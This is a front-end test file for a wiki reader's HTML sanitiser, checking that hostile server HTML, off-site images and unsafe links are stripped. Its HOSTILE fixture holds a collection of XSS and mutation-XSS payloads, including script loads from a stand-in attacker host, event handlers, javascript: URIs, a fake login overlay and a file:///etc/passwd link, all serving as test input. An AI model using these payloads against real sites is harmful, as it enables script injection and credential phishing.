// @vitest-environment jsdom
import { cleanup, fireEvent, render, screen } from "@testing-library/react";
import { readFileSync } from "node:fs";
import { afterEach, expect, test, vi } from "vitest";
import { IdentityProvider } from "../../state/identity";
import { WorkspaceProvider } from "../../state/workspace";
import { ALLOWED_TAGS, DROPPED_TAGS, KEPT_CLASSES, sanitise } from "./sanitise";
import { WikiLink } from "./WikiLink";
import { WikiReaderProvider } from "./WikiReader";
import { WikiSplit } from "./WikiSplit";

const answer = vi.hoisted(() => {
  const answer = { html: "" };
  globalThis.Request = class extends Request {
    constructor(input: string | URL | Request, init?: RequestInit) {
      super(typeof input === "string" ? new URL(input, "http://localhost") : input, init);
    }
  };
  globalThis.fetch = async () =>
    Response.json({
      title: "Whip",
      page: "Whip",
      revid: 1,
      url: "javascript:pwned()",
      sections: [],
      html: answer.html,
      fetched_at: new Date().toISOString(),
      from_cache: false,
    });
  return answer;
});
afterEach(cleanup);

function clean(html: string): string {
  const holder = document.createElement("div");
  holder.append(sanitise(html));
  return holder.innerHTML;
}

/** What a server that never cleaned anything, or that someone else answers for, could send. */
const HOSTILE = `
  <script>pwned()</script><script src="https://evil.example/x.js"></script>
  <style>.topbar { display: none } @import "https://evil.example/x.css";</style>
  <link rel="stylesheet" href="https://evil.example/x.css"><base href="https://evil.example/">
  <meta http-equiv="refresh" content="0;url=https://evil.example/">
  <img src="x" onerror="pwned()"><img src="https://runescape.wiki/a.png" onload="pwned()" style="x:y">
  <div id="root" class="topbar primary-action wikitable" onclick="pwned()"
    style="position:fixed;inset:0;z-index:99999">Your session has ended</div>
  <iframe src="https://evil.example/"></iframe><iframe srcdoc="<script>pwned()</script>"></iframe>
  <object data="https://evil.example/"></object><embed src="https://evil.example/">
  <svg onload="pwned()"><a href="javascript:pwned()"><text>x</text></a><style>*{}</style></svg>
  <form action="https://evil.example/"><label>Access token<input name="childNodes"></label>
    <button formaction="javascript:pwned()">Sign in</button></form>
  <a href="javascript:pwned()">one</a><a href="JaVa&#9;Script:pwned()">two</a>
  <a href="data:text/html,<script>pwned()</script>">three</a><a href="vbscript:pwned()">four</a>
  <a href="blob:https://runescape.wiki/x">five</a><a href="//evil.example/">six</a>
  <a href="/api/session">seven</a><a href="https://runescape.wiki@evil.example/">eight</a>
  <a href="tauri://localhost/">nine</a><a href="file:///etc/passwd">ten</a>
  <a href="https://evil.example/" target="_top" ping="https://evil.example/" download>eleven</a>
  <a href="javascript:pwned()" data-wiki-page="Bank" data-wiki-anchor="A &quot;b&quot;">twelve</a>
  <a href="https://evil.example/" data-wiki-page="../../evil">thirteen</a>
  <template><img src="x" onerror="pwned()"></template><noscript><p title="</noscript><img src=x
    onerror=pwned()>"></p></noscript>
  <custom-element is="x" onclick="pwned()"><p tabindex="0" contenteditable autofocus
    data-action="x" aria-label="x" role="alert" slot="x" part="x">kept text</p></custom-element>
  <math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=pwned()&gt;">
  </mglyph></table></mtext></math>`; // last, because the comment in it goes on to the end

test("a server's own HTML never gets into the page, whatever it sends", async () => {
  answer.html = HOSTILE;
  render(
    <IdentityProvider>
      <WorkspaceProvider>
        <WikiReaderProvider>
          <WikiSplit>
            <WikiLink url="https://runescape.wiki/w/Whip">Read</WikiLink>
          </WikiSplit>
        </WikiReaderProvider>
      </WorkspaceProvider>
    </IdentityProvider>,
  );
  fireEvent.click(screen.getByRole("link", { name: "Read" }));
  await screen.findByText("kept text");
  const article = document.querySelector(".wiki-article")!;
  const elements = [...article.querySelectorAll("*")];
  const allowed = new Set([
    ..."alt class colspan decoding height href id loading open referrerpolicy rel rowspan scope".split(" "),
    ..."src start target title value width data-wiki-page data-wiki-anchor".split(" "),
  ]);
  for (const element of elements) {
    expect(ALLOWED_TAGS).toContain(element.localName);
    expect(element.namespaceURI).toBe("http://www.w3.org/1999/xhtml");
    for (const { name } of element.attributes) expect(allowed).toContain(name);
    for (const name of element.classList) expect(KEPT_CLASSES).toContain(name);
    if (element.id) expect(element.id).toMatch(/^wiki-sec-/);
  }
  expect(article.innerHTML).not.toMatch(/pwned|javascript:|position|<!--/i);
  expect(article.textContent).not.toMatch(/Access token|Sign in/);

  const images = [...article.querySelectorAll("img")].map((image) => image.src);
  expect(images).toEqual(["https://runescape.wiki/a.png"]);
  const links = [...article.querySelectorAll("a")].map((a) => [a.textContent, a.href, a.target]);
  expect(links).toEqual([
    ["eleven", "https://evil.example/", "_blank"],
    ["twelve", 'https://runescape.wiki/w/Bank#A_%22b%22', ""],
  ]);
  const live = screen.getByRole<HTMLAnchorElement>("link", { name: "Live wiki" });
  expect(live.href).toBe("https://runescape.wiki/w/Whip");
});

test("what the server makes of an article comes through", () => {
  const html =
    '<div class="hatnote">For another, see <a href="https://runescape.wiki/w/A/B_(c)" ' +
    'rel="noopener noreferrer" data-wiki-page="A/B (c)">this</a>.</div>' +
    '<h2 id="wiki-sec-A_&amp;_B" title="A &lt;b&gt;">A &amp; B</h2>' +
    '<table class="wikitable"><tbody><tr><th colspan="2" scope="col">x</th><td rowspan="3">y</td>' +
    "</tr></tbody></table>" +
    '<img src="https://img.runescape.wiki/a.png?1" alt="A" loading="lazy" ' +
    'referrerpolicy="no-referrer" width="10" height="20"><ol start="3"><li value="7">z</li></ol>' +
    '<details open=""><summary>More</summary><br><sup>1</sup></details>' +
    '<a href="https://www.youtube.com/watch?v=1&amp;t=2" target="_blank" ' +
    'rel="noopener noreferrer">video</a>';
  const holder = document.createElement("div");
  // All that is added: scrolling doesn't have to wait until a picture is ready to be drawn.
  holder.innerHTML = html.replace("<img ", '<img decoding="async" ');
  const ours = document.createElement("div");
  ours.append(sanitise(html));
  // The order of attributes says nothing.
  expect(ours.isEqualNode(holder)).toBe(true);
});

test.each([
  "http://runescape.wiki/a.png",
  "https://runescape.wiki.evil.example/a.png",
  "https://evilrunescape.wiki/a.png",
  "https://evil.example/a.png",
  "https://runescape.wiki:8443/a.png",
  "https://x@runescape.wiki/a.png",
  "//runescape.wiki/a.png",
  "/images/a.png",
  "data:image/svg+xml,<svg onload=x>",
  "tauri://localhost/icon.svg",
  "https:\\\\runescape.wiki\\a.png",
  "https:runescape.wiki/a.png",
  "",
])("a picture at %s isn't loaded", (src) => {
  expect(clean(`<p>a<img src="${src}" srcset="https://evil.example/x.png 1x">b</p>`)).toBe("<p>ab</p>");
});

test("text stays text, and deep nesting is no problem", () => {
  expect(clean("&lt;img src=x onerror=x&gt; &amp;amp;")).toBe("&lt;img src=x onerror=x&gt; &amp;amp;");
  expect(clean(`${"<div>".repeat(1000)}deep`)).toContain("deep");
  expect(clean("")).toBe("");
});

test("the lists are the server's", () => {
  const python = readFileSync("../api/rs3_workbench/adapters/wiki_html.py", "utf8");
  const list = (name: string) => {
    const [, text] = new RegExp(`^${name} = _names\\(\\s*"""([^"]*)"""`, "m").exec(python)!;
    return text!.trim().split(/\s+/).sort();
  };
  expect([...ALLOWED_TAGS].sort()).toEqual(list("ALLOWED_TAGS"));
  expect([...DROPPED_TAGS].sort()).toEqual(list("_DROPPED_TAGS"));
  expect([...KEPT_CLASSES].sort()).toEqual(list("_KEPT_CLASSES"));
});
